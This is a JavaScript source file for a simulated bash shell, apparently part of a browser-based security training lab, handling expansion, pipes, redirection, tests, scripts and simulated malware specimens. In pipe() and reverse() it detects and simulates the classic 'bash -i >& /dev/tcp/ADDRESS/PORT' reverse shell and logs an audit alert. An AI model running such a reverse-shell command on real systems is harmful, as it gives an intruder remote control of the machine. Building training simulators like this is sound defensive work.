import { norm, basename } from './fs.js';
import { COMMANDS } from './commands.js';
import { c, strip } from './util.js';
import { specimenOf, runSpecimen } from './malware.js';
import { ShErr, program, plain, closing, braces, like, pattern, arith } from './syntax.js';
export { ShErr };

/* `exit`, `break`, `continue` and `return` on their way to the place they end */
class Jump {
  constructor(kind, n) {
    this.kind = kind;
    this.n = n;
  }
}
export const jump = (kind, n) => {
  throw new Jump(kind, n);
};
const isAbort = (e) => e?.name === 'AbortError';
const STEPS = 50000, // no script here needs more, so one that does has lost its way
  LONGEST = 1e6;

export class Shell {
  constructor(world, host, user, o = {}) {
    this.w = world;
    this.quiet = o.quiet;
    this.onTyped = o.onTyped; // for a shell nobody sits at: gets each command instead of the world's events
    this.frames = [];
    this.hist = [];
    this.last = 0;
    this.push(host, user, { cwd: o.cwd, env: o.env, via: o.via });
  }
  push(h, user, o = {}) {
    const u = h.users[user];
    const cwd = o.cwd || (h.fs.get(u.home) ? u.home : '/');
    this.frames.push({
      h,
      u,
      env: { HOME: u.home, USER: user, SHELL: '/bin/bash', PATH: '/usr/local/bin:/usr/bin:/bin', ...(o.env || {}) },
      cwd,
    });
    const { env, ...rest } = o;
    void env;
    Object.assign(this.f, rest, { cwd });
  }
  get f() {
    return this.frames[this.frames.length - 1];
  }
  get ps1() {
    const f = this.f;
    const d =
      f.cwd === f.u.home
        ? '~'
        : f.cwd.startsWith(f.u.home + '/') && f.u.home !== '/'
          ? '~' + f.cwd.slice(f.u.home.length)
          : f.cwd;
    return { user: f.u.name, host: f.h.name, dir: d, root: f.u.uid === 0 };
  }
  path(p) {
    return norm(p, this.f.cwd, this.f.u.home);
  }
  checkAlive(out) {
    while (
      this.frames.length > 1 &&
      this.f.pid &&
      (!this.f.h.procs.some((p) => p.pid === this.f.pid) || this.f.h.isolated)
    ) {
      const f = this.frames.pop();
      out(c.red(`Connection to ${f.h.name} closed by remote host.\n`));
      this.last = 255;
      return false;
    }
    return true;
  }
  /* ---- variables ---- */
  get(name) {
    const f = this.f;
    if (/^\d+$/.test(name)) return +name ? f.args?.[name - 1] : f.file || 'bash';
    return (
      { '?': () => this.last, $: () => 4242, '#': () => f.args?.length || 0, '!': () => 4243, PWD: () => f.cwd }[
        name
      ]?.() ?? (Object.hasOwn(f.env, name) ? f.env[name] : undefined)
    );
  }
  set(name, v) {
    v = String(v);
    if (v.length > LONGEST) throw Object.assign(new ShErr(`${name}: this value has grown too long`), { fatal: true });
    this.f.env[name] = v;
  }
  /* what stands between ${ and } */
  async param(t, io) {
    const m = t.match(/^(#?)(\w+|[?#@*$!])([\s\S]*)$/);
    if (!m) throw new ShErr(`\${${t}}: bad substitution`);
    const [, len, name, rest] = m,
      v = /^[@*]$/.test(name) ? (this.f.args || []).join(' ') : this.get(name);
    const text = async (s) => (await this.pieces(s, 'd', io)).map((p) => p.s ?? p.list.join(' ')).join('');
    const bare = async (s) => text(s.replace(/^(["'])([\s\S]*)\1$/, '$2'));
    const s = String(v ?? '');
    if (len && !rest) return String(s.length);
    if (len) throw new ShErr(`\${${t}}: bad substitution`);
    if (!rest) return s;
    let k;
    if ((k = rest.match(/^(:?)([-=+?])([\s\S]*)$/))) {
      const there = k[1] ? s !== '' : v !== undefined;
      if (k[2] === '+') return there ? bare(k[3]) : '';
      if (there) return s;
      const d = await bare(k[3]);
      if (k[2] === '?') throw new ShErr(`${name}: ${d || 'parameter null or not set'}`);
      if (k[2] === '=') this.set(name, d);
      return d;
    }
    if ((k = rest.match(/^:\s*(-?\d+|\$?\w+)(?::\s*(-?\d+|\$?\w+))?$/))) {
      const n = (x) => arith(x.replace('$', ''), this.f.env),
        from = n(k[1]);
      if (k[2] == null) return s.slice(from);
      const to = n(k[2]);
      return to < 0 ? s.slice(from, to) : s.slice(from).slice(0, to);
    }
    if ((k = rest.match(/^(##?|%%?)([\s\S]*)$/))) {
      const p = await bare(k[2]);
      const cuts = Array.from({ length: s.length + 1 }, (_, i) => i);
      const front = k[1][0] === '#';
      if (front === (k[1].length === 2)) cuts.reverse();
      const at = cuts.find((i) => like(front ? s.slice(0, i) : s.slice(i), p));
      return at == null ? s : front ? s.slice(at) : s.slice(0, at);
    }
    if ((k = rest.match(/^(\/\/?)((?:\\.|[^/])+)(?:\/([\s\S]*))?$/))) {
      const p = pattern((await bare(k[2])).replace(/\\\//g, '/')).replace(/\\s\\S\]\*/g, '\\s\\S]*?'),
        to = await bare(k[3] || '');
      return s.replace(new RegExp(p, k[1] === '//' ? 'g' : ''), () => to);
    }
    if (rest === '^^') return s.toUpperCase();
    if (rest === ',,') return s.toLowerCase();
    if (rest === '^') return s.slice(0, 1).toUpperCase() + s.slice(1);
    if (rest[0] === '[')
      throw new ShErr('numbered lists are not part of this shell. Loop over the words of a variable.');
    throw new ShErr(`\${${t}}: bad substitution`);
  }
  /* text with $ in it -> { s, exp } for plain and filled-in pieces, { list } for "$@" */
  async pieces(t, q, io) {
    const out = [];
    let lit = '';
    const put = (p) => {
      if (lit) out.push({ s: lit });
      lit = '';
      out.push(p);
    };
    for (let i = 0; i < t.length; i++) {
      const ch = t[i],
        nx = t[i + 1];
      if (ch === '`') {
        const e = t.indexOf('`', i + 1);
        if (e > 0) {
          put({ s: await this.sub(t.slice(i + 1, e), io), exp: true });
          i = e;
          continue;
        }
      }
      if (ch !== '$' || nx == null) {
        lit += ch;
        continue;
      }
      if (nx === '(') {
        const e = closing(t, i + 1);
        if (e > 0) {
          const inner = t.slice(i + 2, e - 1);
          if (inner[0] === '(' && inner.endsWith(')') && closing(inner, 0) === inner.length)
            put({ s: String(await this.calc(inner.slice(1, -1), io)), exp: true });
          else put({ s: await this.sub(inner, io), exp: true });
          i = e - 1;
          continue;
        }
      } else if (nx === '{') {
        const e = closing(t, i + 1, '{', '}');
        if (e > 0) {
          const inner = t.slice(i + 2, e - 1);
          put(inner === '@' && q ? { list: this.f.args || [] } : { s: await this.param(inner, io), exp: true });
          i = e - 1;
          continue;
        }
      } else {
        const n = t.slice(i + 1).match(/^(?:[A-Za-z_]\w*|\d|[?#@*$!])/)?.[0];
        if (n) {
          if (n === '@' && q) put({ list: this.f.args || [] });
          else put({ s: String(/[@*]/.test(n) ? (this.f.args || []).join(' ') : (this.get(n) ?? '')), exp: true });
          i += n.length;
          continue;
        }
      }
      lit += ch;
    }
    if (lit) out.push({ s: lit });
    return out;
  }
  async calc(text, io) {
    return arith((await this.pieces(text, 'd', io)).map((p) => p.s ?? p.list.join(' ')).join(''), this.f.env);
  }
  /* one word without splitting, as in case, [[ ]] and name=value. With `glob`, what was quoted stays literal. */
  async one(parts, io, glob) {
    let s = '';
    for (const p of parts || []) {
      let t = p.t;
      if (p.q !== 's') {
        if (!p.q && !s && (t === '~' || t.startsWith('~/'))) t = this.f.u.home + t.slice(1);
        t = (await this.pieces(t, 'd', io)).map((x) => x.s ?? x.list.join(' ')).join('');
      }
      s += glob && p.q ? t.replace(/[*?[\]]/g, '[$&]') : t;
    }
    return s;
  }
  async expand(words, io) {
    const out = [];
    const ifs = this.f.env.IFS ?? ' \t\n',
      cut = new RegExp(`[${ifs.replace(/[\]\\^-]/g, '\\$&') || '\\0'}]`),
      soft = !ifs.trim();
    for (const word of words)
      for (const parts of braces(word)) {
        if (!parts[0]?.q && /^\w+\+?=/.test(parts[0]?.t || '')) {
          const k = parts[0].t.indexOf('=') + 1;
          out.push(
            parts[0].t.slice(0, k) + (await this.one([{ t: parts[0].t.slice(k), q: '' }, ...parts.slice(1)], io)),
          );
          continue;
        }
        let cur = null;
        const flush = () => {
          if (!cur) return;
          const g = cur.glob ? this.glob(cur.s) : [];
          out.push(...(g.length ? g : [cur.s]));
          cur = null;
        };
        const add = (s, glob) => {
          cur ??= { s: '', glob: false };
          cur.s += s;
          if (glob && /[*?]/.test(s)) cur.glob = true;
        };
        for (const p of parts) {
          if (p.q === 's') {
            add(p.t);
            continue;
          }
          let t = p.t;
          if (!p.q && !cur && (t === '~' || t.startsWith('~/'))) t = this.f.u.home + t.slice(1);
          if (p.q) add('');
          for (const x of await this.pieces(t, p.q, io)) {
            if (x.list) {
              if (!x.list.length && parts.length === 1) cur = null;
              x.list.forEach((v, i) => {
                if (i) flush();
                add(v);
              });
            } else if (p.q || !x.exp) add(x.s, !p.q);
            else if (x.s) {
              const bits = x.s.split(cut);
              bits.forEach((b, i) => {
                if (i) flush();
                if (b || (!soft && i < bits.length - 1)) add(b, true);
              });
            }
          }
        }
        flush();
      }
    return out;
  }
  /* the output of $( ). Errors go past it to the screen. */
  async sub(cmd, io) {
    let o = '';
    const f = this.f;
    this.frames.push({ ...f, env: { ...f.env }, inner: true });
    const depth = this.frames.length;
    try {
      await this.exec(cmd, { ...io, err: io.err || io.out, out: (s) => (o += s), nested: true });
    } catch (e) {
      if (!(e instanceof Jump)) throw e;
    } finally {
      this.subbed = this.last;
      this.frames.splice(depth - 1);
    }
    return strip(o).replace(/\n+$/, '');
  }
  glob(pat) {
    const abs = this.path(pat),
      segs = abs.split('/').filter(Boolean);
    let cur = ['/'];
    for (const s of segs) {
      const re = new RegExp(
        '^' +
          s
            .replace(/[.+^${}()|[\]\\]/g, '\\$&')
            .replace(/\*/g, '.*')
            .replace(/\?/g, '.') +
          '$',
      );
      cur = cur.flatMap((d) =>
        /[*?]/.test(s)
          ? this.f.h.fs
              .list(d)
              .filter((n) => re.test(n) && (s[0] === '.' || n[0] !== '.'))
              .map((n) => (d === '/' ? '' : d) + '/' + n)
          : this.f.h.fs.get((d === '/' ? '' : d) + '/' + s)
            ? [(d === '/' ? '' : d) + '/' + s]
            : [],
      );
    }
    if (pat.startsWith('/')) return cur;
    const base = this.f.cwd === '/' ? '/' : this.f.cwd + '/';
    return cur.map((p) => (p.startsWith(base) ? p.slice(base.length) : p));
  }
  async exec(line, io) {
    const top = !io.nested && !this.quiet;
    const at = this.f;
    let cap = '';
    const keep = (to) => (s) => {
      s = String(s);
      if (cap.length < 60000) cap += s;
      if (rec) rec.out = cap;
      to(s);
    };
    const o = { ...io, out: keep(io.out), err: keep(io.err || io.out) };
    /* what is typed, with the answers to questions such as a password. It is filled in while the command runs. */
    const rec =
      top && line.trim()
        ? { line: line.trim(), host: at.h.name, user: at.u.name, sh: this, typed: [], out: '', code: null, now: null }
        : null;
    if (rec) {
      if (io.prompt)
        o.prompt = async (...a) => {
          const v = await io.prompt(...a);
          rec.typed.push(v);
          return v;
        };
      if (this.onTyped) this.onTyped(rec);
      else this.w.emit('typed', { cmd: rec });
    }
    try {
      if (!this.checkAlive(o.out)) return this.last;
      const { list, err } = program(line);
      if (top) this.steps = 0;
      await this.run(list, o);
      if (err) throw err;
    } catch (e) {
      if (io.nested && (isAbort(e) || e instanceof Jump)) throw e;
      if (isAbort(e)) {
        o.out('^C\n');
        this.last = 130;
      } else if (e instanceof Jump) {
        /* `exit` ends the login; break and friends mean nothing out here */
        if (e.kind === 'exit') {
          this.last = e.n;
          await this.pipe([{ words: [[{ t: 'logout', q: '' }]], redir: [] }], 0, null, o);
        }
      } else if (e instanceof ShErr) {
        this.complain(e, o);
      } else {
        o.out(`bash: internal error: ${e.message}\n`);
        console.error(e);
        this.last = 1;
      }
    }
    if (rec) {
      rec.code = this.last;
      rec.now = { host: this.f.h.name, user: this.f.u.name };
      if (!this.onTyped)
        this.w.emit('cmd', {
          line: rec.line,
          host: rec.host,
          user: rec.user,
          out: strip(cap),
          code: this.last,
          cwd: this.f.cwd,
          now: rec.now,
        });
    }
    return this.last;
  }
  /* who speaks in an error message */
  get who() {
    return this.f.file ? `${this.f.file}: line ${this.f.line || 1}` : 'bash';
  }
  complain(e, io) {
    if (e.line && this.f.file) this.f.line = e.line;
    (io.err || io.out)(`${this.who}: ${e.message}\n`);
    this.last = e.code;
  }
  /* between two commands: lets the window breathe, and notices Ctrl+C */
  async breathe(io) {
    if (io.signal?.aborted || this.w.dead) throw new DOMException('interrupted', 'AbortError');
    this.steps = (this.steps || 0) + 1;
    if (this.steps > STEPS) {
      this.steps = 0;
      io.err?.(`${this.who}: stopped after ${STEPS} commands. Does this loop ever end?\n`);
      throw new DOMException('interrupted', 'AbortError');
    }
    const now = performance.now();
    if (now - (this.breath ?? now) > 12) {
      await new Promise((r) => setTimeout(r));
      this.breath = performance.now();
    } else this.breath ??= now;
  }
  /* commands one after another. `tested` is set where a failure is an answer and not a mistake. */
  async run(list, io, tested) {
    for (const [k, { pipe, join, neg, line }] of list.entries()) {
      if ((join === '&&' && this.last !== 0) || (join === '||' && this.last === 0)) continue;
      await this.breathe(io);
      if (this.f.file) this.f.line = line;
      try {
        this.last = await this.pipe(pipe, 0, null, io);
      } catch (e) {
        if (!(e instanceof ShErr)) throw e;
        this.complain(e, io);
        if (e.fatal) throw new DOMException('stopped', 'AbortError');
      }
      if (neg) this.last = this.last ? 0 : 1;
      else if (this.last && this.f.strict && !tested && !['&&', '||'].includes(list[k + 1]?.join))
        jump('exit', this.last);
    }
    return this.last;
  }
  async body(list, io) {
    this.last = 0;
    return this.run(list, io);
  }
  /* runs a loop body once. Returns true when the loop is over. */
  async turn(list, io) {
    await this.breathe(io);
    const { h, pid } = this.f;
    if (pid && (h.isolated || !h.procs.some((p) => p.pid === pid))) throw new DOMException('logged out', 'AbortError');
    try {
      await this.run(list, io);
    } catch (e) {
      if (!(e instanceof Jump) || !['break', 'continue'].includes(e.kind)) throw e;
      if (e.n > 1) jump(e.kind, e.n - 1);
      return e.kind === 'break';
    }
  }
  async test(list, io) {
    return (await this.run(list, io, true)) === 0;
  }
  async compound(cmd, io) {
    const f = this.f;
    switch (cmd.kind) {
      case 'function':
        (f.funcs ??= {})[cmd.name] = cmd.body;
        return 0;
      case 'group':
        return this.body(cmd.body, io);
      case 'arith':
        return (await this.calc(cmd.text, io)) ? 0 : 1;
      case 'cond':
        return (await this.cond(cmd.parts, io)) ? 0 : 1;
      case 'if':
        for (const arm of cmd.arms) if (!arm.test || (await this.test(arm.test, io))) return this.body(arm.body, io);
        return 0;
      case 'case': {
        const v = await this.one(cmd.subject, io);
        for (const arm of cmd.arms)
          for (const p of arm.pats) if (like(v, await this.one(p, io, true))) return this.body(arm.body, io);
        return 0;
      }
      case 'for': {
        const items = cmd.items ? await this.expand(cmd.items, io) : f.args || [];
        this.last = 0;
        for (const v of items) {
          this.set(cmd.name, v);
          if (await this.turn(cmd.body, io)) return 0;
        }
        return this.last;
      }
      case 'count': {
        const [from, to, step] = cmd.parts;
        this.last = 0;
        for (await this.calc(from, io); !to.trim() || (await this.calc(to, io)); await this.calc(step, io))
          if (await this.turn(cmd.body, io)) return 0;
        return this.last;
      }
      case 'while': {
        let code = 0;
        while ((await this.test(cmd.test, io)) !== cmd.until) {
          if (await this.turn(cmd.body, io)) return 0;
          code = this.last;
        }
        return code;
      }
    }
  }
  /* [[ ... ]] */
  async cond(T, io) {
    let i = 0;
    const or = async () => {
      let v = await and();
      while (T[i]?.op === '||') {
        i++;
        v = (await and()) || v;
      }
      return v;
    };
    const and = async () => {
      let v = await not();
      while (T[i]?.op === '&&') {
        i++;
        v = (await not()) && v;
      }
      return v;
    };
    const not = async () => {
      if (plain(T[i]) === '!') {
        i++;
        return !(await not());
      }
      if (plain(T[i]) === '(') {
        i++;
        const v = await or();
        if (plain(T[i++]) !== ')') throw new ShErr('syntax error in conditional expression', 2);
        return v;
      }
      const a = T[i++];
      if (!a?.w) throw new ShErr('syntax error in conditional expression', 2);
      if (/^-[a-zA-Z]$/.test(plain(a) || '') && T[i]?.w) return this.holds([plain(a), await this.one(T[i++].w, io)]);
      const left = await this.one(a.w, io),
        op = T[i]?.op || plain(T[i]);
      if (!op || op === '&&' || op === '||' || op === ')') return left !== '';
      const right = T[i + 1]?.w;
      i += 2;
      if (!right) throw new ShErr('syntax error in conditional expression', 2);
      if (op === '==' || op === '=') return like(left, await this.one(right, io, true));
      if (op === '!=') return !like(left, await this.one(right, io, true));
      if (op === '=~') {
        try {
          return new RegExp(await this.one(right, io)).test(left);
        } catch {
          throw new ShErr('invalid regular expression', 2);
        }
      }
      return this.holds([left, op, await this.one(right, io)]);
    };
    const v = await or();
    if (i < T.length) throw new ShErr('syntax error in conditional expression', 2);
    return v;
  }
  /* what is left of the text that a loop or a login was given */
  rest(io) {
    const s = io.input?.s || '';
    if (io.input) io.input.s = '';
    return s;
  }
  /* one test: [ "$a" -gt 5 ], [ -f notes.txt ] */
  holds(a) {
    if (a[0] === '!' && a.length > 1) return !this.holds(a.slice(1));
    if (a.length < 2) return !!a[0];
    if (a.length === 2) {
      const [op, v] = a,
        p = this.path(v || '.'),
        n = v ? this.f.h.fs.get(p) : null;
      switch (op) {
        case '-z':
          return v === '';
        case '-n':
          return v !== '';
        case '-e':
          return !!n;
        case '-f':
          return n?.type === 'f';
        case '-d':
          return n?.type === 'd';
        case '-s':
          return !!n && n.type === 'f' && n.content.length > 0;
        case '-r':
        case '-w':
        case '-x':
          return !!n && this.f.h.fs.can(this.f.u, p, op[1]);
      }
      throw new ShErr(`[: ${op}: unary operator expected`, 2);
    }
    if (a.length > 3) {
      for (const op of ['-o', '-a']) {
        const k = a.indexOf(op);
        if (k > 0) {
          const l = this.holds(a.slice(0, k)),
            r = this.holds(a.slice(k + 1));
          return op === '-o' ? l || r : l && r;
        }
      }
      throw new ShErr('[: too many arguments', 2);
    }
    const [l, op, r] = a;
    if (op === '=' || op === '==') return l === r;
    if (op === '!=') return l !== r;
    if (op === '<') return l < r;
    if (op === '>') return l > r;
    if (!['-eq', '-ne', '-lt', '-le', '-gt', '-ge'].includes(op))
      throw new ShErr(`[: ${op}: binary operator expected`, 2);
    for (const v of [l, r]) if (!/^\s*[-+]?\d+\s*$/.test(v)) throw new ShErr(`[: ${v}: integer expression expected`, 2);
    return { '-eq': +l === +r, '-ne': +l !== +r, '-lt': +l < +r, '-le': +l <= +r, '-gt': +l > +r, '-ge': +l >= +r }[op];
  }
  async pipe(cmds, i, stdin, io) {
    const cmd = cmds[i],
      last = i === cmds.length - 1;
    if (cmd.kind === 'function') return this.compound(cmd, io);
    this.subbed = null;
    const words = await this.expand(cmd.words, io);
    if (this.f.trace && words.length) (io.err || io.out)(c.dim(`+ ${words.join(' ')}`) + '\n');
    let outTo = null,
      app = false,
      errNull = false,
      errOut = false,
      toErr = false;
    for (const r of cmd.redir) {
      if (r.op === '2>&1') {
        errOut = true;
        continue;
      }
      if (r.op === '>&2') {
        toErr = true;
        continue;
      }
      if (r.op === '<<' || r.op === '<<<') {
        stdin = (await this.one(r.w, io)) + (r.op === '<<<' ? '\n' : '');
        continue;
      }
      const [f] = await this.expand([r.w], io);
      if (!f) throw new ShErr('ambiguous redirect');
      /* the classic bash reverse shell: bash -i >& /dev/tcp/ADDRESS/PORT */
      const rs = f?.match(/^\/dev\/tcp\/([\w.-]+)\/(\d+)$/);
      if (rs && /^(ba|da)?sh$/.test(basename(words[0] || ''))) return this.reverse(rs[1], +rs[2], io);
      if (r.op === '<') {
        const p = this.path(f);
        this.need(p, 'r', f);
        stdin = this.f.h.fs.read(p);
      } else if (r.op.startsWith('2')) errNull = true;
      else {
        if (r.op === '&>' || r.op === '>&') errOut = true;
        outTo = f;
        app = r.op === '>>';
      }
    }
    if (outTo && outTo !== '/dev/null') {
      const p = this.path(outTo);
      if (!this.f.h.fs.canCreate(this.f.u, p))
        throw new ShErr(
          `${outTo}: ${this.f.h.fs.get(norm(p + '/..')) ? 'Permission denied' : 'No such file or directory'}`,
        );
      if (this.f.h.fs.get(p)?.type === 'd') throw new ShErr(`${outTo}: Is a directory`);
    }
    let buf = '',
      chain = Promise.resolve(),
      streamed = false;
    const live =
      !last &&
      !outTo &&
      !(/tcpdump|ping/.test(words[0]) && words.some((x) => /^-\w*[rc]$/.test(x))) &&
      ['tail', 'tcpdump', 'ping', 'journalctl'].includes(basename(words[0] || '')) &&
      words.some((x) => /^-\w*f$/.test(x) || /tcpdump|ping/.test(x));
    const fhost = this.f.h;
    const out = (s) => {
      s = String(s);
      if (toErr) (io.err || io.out)(s);
      else if (outTo) buf += strip(s);
      else if (last) io.out(s);
      else if (live) {
        streamed = true;
        chain = chain.then(() => this.pipe(cmds, i + 1, s, io));
      } else buf += s;
    };
    const err = (s) => {
      if (errNull) return;
      if (errOut) out(s);
      else (io.err || io.out)(s);
    };
    let code;
    /* in a pipe, a loop works on copies of the variables, as in a real shell */
    const apart = cmd.kind && cmds.length > 1,
      depth = this.frames.length;
    if (apart) this.frames.push({ ...this.f, env: { ...this.f.env }, inner: true });
    try {
      code = cmd.kind
        ? await this.compound(cmd, { ...io, out, err, nested: true, input: stdin == null ? io.input : { s: stdin } })
        : await this.call(words, { stdin, out, err, io, tty: last && !outTo });
    } catch (e) {
      if (!apart || !(e instanceof Jump)) throw e;
      code = e.kind === 'exit' ? e.n : 0;
    } finally {
      if (apart) this.frames.splice(depth, 1);
      if (outTo && outTo !== '/dev/null') {
        const p = this.path(outTo);
        if (app && fhost.fs.get(p)) fhost.fs.append(p, buf);
        else fhost.fs.put(p, buf, fhost.fs.get(p) ? {} : { owner: this.f.u.name });
        this.w.emit('fs', { host: fhost.name, path: p });
        buf = '';
      }
    }
    await chain;
    return last || streamed ? code : this.pipe(cmds, i + 1, strip(buf), io);
  }
  need(p, m, shown) {
    const fs = this.f.h.fs,
      n = fs.get(p);
    if (!n) {
      if (!fs.can(this.f.u, norm(p + '/..'), 'x') && fs.get(norm(p + '/..')))
        throw new ShErr(`${shown}: Permission denied`);
      throw new ShErr(`${shown}: No such file or directory`);
    }
    if (!fs.can(this.f.u, p, m)) throw new ShErr(`${shown}: Permission denied`);
    return n;
  }
  /* run an already-expanded argv. asUser lets sudo and SUID programs change identity. */
  async call(words, x, asUser) {
    if (!words.length) return 0;
    let [name, ...args] = words;
    const asg = name.match(/^([A-Za-z_]\w*)(\+?)=(.*)$/s);
    if (asg) {
      const [, k, more, v] = asg,
        env = this.f.env,
        old = env[k];
      this.set(k, (more ? (old ?? '') : '') + v);
      if (words.length === 1) return this.subbed ?? 0; // name=$(command) is as good as its command
      /* in front of a command it counts for that command only */
      try {
        return await this.call(args, x, asUser);
      } finally {
        if (old === undefined) delete env[k];
        else env[k] = old;
      }
    }
    const f = this.f,
      h = f.h;
    let u = asUser || f.u;
    const own = f.funcs && Object.hasOwn(f.funcs, name) && f.funcs[name];
    if (own) return this.fn(own, args, x);
    const cmdName = basename(name);
    let def = COMMANDS[cmdName];
    if (!def?.builtin) {
      let p = name.includes('/')
        ? this.path(name)
        : ['/usr/local/bin/', '/usr/bin/', '/bin/'].map((d) => d + name).find((q) => h.fs.get(q));
      let node = p && h.fs.get(p);
      if (node && p === '/usr/bin/bash') node = h.fs.get('/bin/bash');
      if (!node) {
        x.err(
          name.includes('/')
            ? `${this.who}: ${name}: No such file or directory\n`
            : `${this.who}: ${name}: command not found\n`,
        );
        return 127;
      }
      if (node.type === 'd') {
        x.err(`${this.who}: ${name}: Is a directory\n`);
        return 126;
      }
      if (!h.fs.can(u, p, 'x')) {
        x.err(`${this.who}: ${name}: Permission denied\n`);
        return 126;
      }
      if (!(node.mode & 0o111)) {
        x.err(`${this.who}: ${name}: Permission denied\n`);
        return 126;
      } // root needs the x as well
      const bin = node.content.match(/^\x7fELF (\S+)/),
        spec = !bin && specimenOf(this.w, node.content);
      if (spec) def = { run: (ctx) => runSpecimen(ctx, spec, p) };
      else if (!bin) return this.script(node.content, args, x, u, name);
      else def = COMMANDS[bin[1]] || null;
      if (!def) {
        x.out(`${cmdName}: (simulated program, no output)\n`);
        return 0;
      }
      if (node.mode & 0o4000 && node.owner === 'root') u = Object.assign(Object.create(u), { suid: h.users.root });
    }
    const ctx = {
      ...x,
      sh: this,
      w: this.w,
      h,
      fs: h.fs,
      u,
      args,
      name: cmdName,
      signal: x.io.signal,
      tty: x.tty,
      sleep: (ms) => this.w.sleep(ms, x.io.signal),
      prompt: (t, hidden) => (x.io.prompt ? x.io.prompt(t, hidden) : null),
      path: (p) => norm(p, f.cwd, f.u.home),
      read: (p) => {
        const q = norm(p, f.cwd, f.u.home),
          n = h.fs.get(q);
        if (!n)
          throw new ShErr(
            `${cmdName}: ${p}: ${h.fs.can(u, norm(q + '/..'), 'x') || !h.fs.get(norm(q + '/..')) ? 'No such file or directory' : 'Permission denied'}`,
          );
        if (n.type === 'd') throw new ShErr(`${cmdName}: ${p}: Is a directory`);
        if (!h.fs.can(u, q, 'r')) throw new ShErr(`${cmdName}: ${p}: Permission denied`);
        return n.content;
      },
      write: (p, s, o) => {
        const q = norm(p, f.cwd, f.u.home);
        if (h.fs.get(q)?.type === 'd') throw new ShErr(`${cmdName}: ${p}: Is a directory`);
        if (!h.fs.canCreate(u, q))
          throw new ShErr(
            `${cmdName}: ${p}: ${h.fs.get(norm(q + '/..')) ? 'Permission denied' : 'No such file or directory'}`,
          );
        h.fs.put(q, s, h.fs.get(q) ? {} : { owner: u.name, group: u.name, ...o });
        this.w.emit('fs', { host: h.name, path: q });
      },
      root: () => {
        if (u.uid !== 0) throw new ShErr(`${cmdName}: Permission denied (you must be root; try sudo)`);
      },
      call: (a, as) => this.call(a, x, as || u),
      input: (files) => (files.length ? files.map((p) => ctx.read(p)).join('') : (x.stdin ?? this.rest(x.io))),
      jump,
    };
    try {
      return (await def.run(ctx)) || 0;
    } catch (e) {
      if (e instanceof ShErr) {
        x.err(e.message + '\n');
        return e.code;
      }
      if (isAbort(e) || e instanceof Jump) throw e;
      console.error(e);
      x.err(`${cmdName}: these arguments do not fit together. See: man ${cmdName}\n`);
      return 2;
    }
  }
  async script(text, args, x, u, name = 'script', o = {}) {
    /* a disk, a photo or a memory image is not a script. Reading a million bytes as commands would freeze the window. */
    if (/\0/.test(text.slice(0, 4096)) || text.length > 200000) {
      x.err(this.who + ': cannot execute binary file: Exec format error\n');
      return 126;
    }
    if (/^#!.*python/.test(text)) {
      x.err(`${basename(name)}: scripts in this lab are written in bash. The first line is #!/bin/bash\n`);
      return 126;
    }
    const at = this.f;
    this.frames.push({
      ...at,
      u,
      env: { ...at.env },
      args,
      file: basename(name),
      line: 1,
      script: true,
      strict: false,
      funcs: {},
      ...o,
    });
    const own = this.f,
      io = { ...x.io, out: x.out, err: x.err, nested: true, input: x.stdin == null ? x.io.input : { s: x.stdin } };
    if (this.frames.length > 200) {
      this.frames.pop();
      throw new ShErr('too many scripts inside each other. Does this one start itself?');
    }
    try {
      const { list, err } = program(text);
      this.last = 0;
      if (!o.check) {
        this.w.emit('script', { host: this.f.h.name, user: u.name, text, args });
        await this.run(list, io);
      }
      if (err) this.complain(err, io);
      return this.last;
    } catch (e) {
      if (!(e instanceof Jump)) throw e;
      return e.n;
    } finally {
      const k = this.frames.indexOf(own);
      if (k >= 0) this.frames.splice(k, 1);
    }
  }
  /* a function of the script: its own $1 and $2, and the variables it calls local */
  async fn(list, args, x) {
    const f = this.f,
      was = { args: f.args, kept: f.kept };
    if ((this.deep = (this.deep || 0) + 1) > 200) {
      this.deep = 0;
      throw new ShErr('too many functions inside each other. Does this one call itself?');
    }
    f.args = args;
    f.kept = new Map();
    try {
      return await this.body(list, {
        ...x.io,
        out: x.out,
        err: x.err,
        nested: true,
        input: x.stdin == null ? x.io.input : { s: x.stdin },
      });
    } catch (e) {
      if (!(e instanceof Jump) || e.kind !== 'return') throw e;
      return e.n;
    } finally {
      this.deep = Math.max(0, this.deep - 1);
      for (const [k, v] of f.kept)
        if (v === undefined) delete f.env[k];
        else f.env[k] = v;
      Object.assign(f, was);
    }
  }
  async reverse(ip, port, io) {
    const dst = this.w.resolve(ip, this.f.h),
      l = this.w.listeners.get(`${dst}:${port}`);
    const srcIp = this.f.h.ips.find((i) => this.w.routable(i, dst));
    if (!l || l.http || !srcIp) {
      io.out(`bash: connect: Connection refused\n`);
      return 1;
    }
    this.w.pkt({ src: srcIp, dst, proto: 'TCP', sport: 40822, dport: port, info: `40822 → ${port} [SYN]`, data: '' });
    const p = this.f.h.proc(this.f.u.name, `bash -i >& /dev/tcp/${ip}/${port} 0>&1`);
    this.f.h.conns.push({ pid: p.pid, local: `${srcIp}:40822`, peer: `${dst}:${port}`, prog: 'bash' });
    this.w.log(this.f.h, 'proc', `audit: EXECVE ppid=nginx uid=${this.f.u.uid} a0="bash" a1="-i" dest=${dst}:${port}`, {
      type: 'revshell',
      sev: 'high',
      user: this.f.u.name,
      ip: dst,
    });
    l.accept({ h: this.f.h, user: this.f.u.name, cwd: this.f.cwd, src: srcIp, pid: p.pid });
    this.w.emit('revshell', { host: this.f.h.name, user: this.f.u.name });
    return 0;
  }
  complete(line) {
    const m = line.match(/(\S*)$/),
      word = m[1],
      first =
        !line.slice(0, m.index).trim() ||
        /[|;&]\s*$/.test(line.slice(0, m.index)) ||
        /\bsudo\s+$/.test(line.slice(0, m.index));
    let opts;
    if (first && !word.includes('/'))
      opts = [...Object.keys(COMMANDS).filter((k) => COMMANDS[k].builtin), ...this.f.h.fs.list('/usr/bin')]
        .filter((k) => k.startsWith(word))
        .map((k) => k + ' ');
    else {
      const k = word.lastIndexOf('/'),
        dir = k >= 0 ? word.slice(0, k + 1) : '',
        part = word.slice(k + 1),
        d = this.path(dir || '.');
      if (!this.f.h.fs.can(this.f.u, d, 'r')) return { word, opts: [] };
      opts = this.f.h.fs
        .list(d)
        .filter((n) => n.startsWith(part) && (part || n[0] !== '.'))
        .map((n) => dir + n + (this.f.h.fs.get((d === '/' ? '' : d) + '/' + n)?.type === 'd' ? '/' : ' '));
    }
    return { word, opts: [...new Set(opts)] };
  }
}
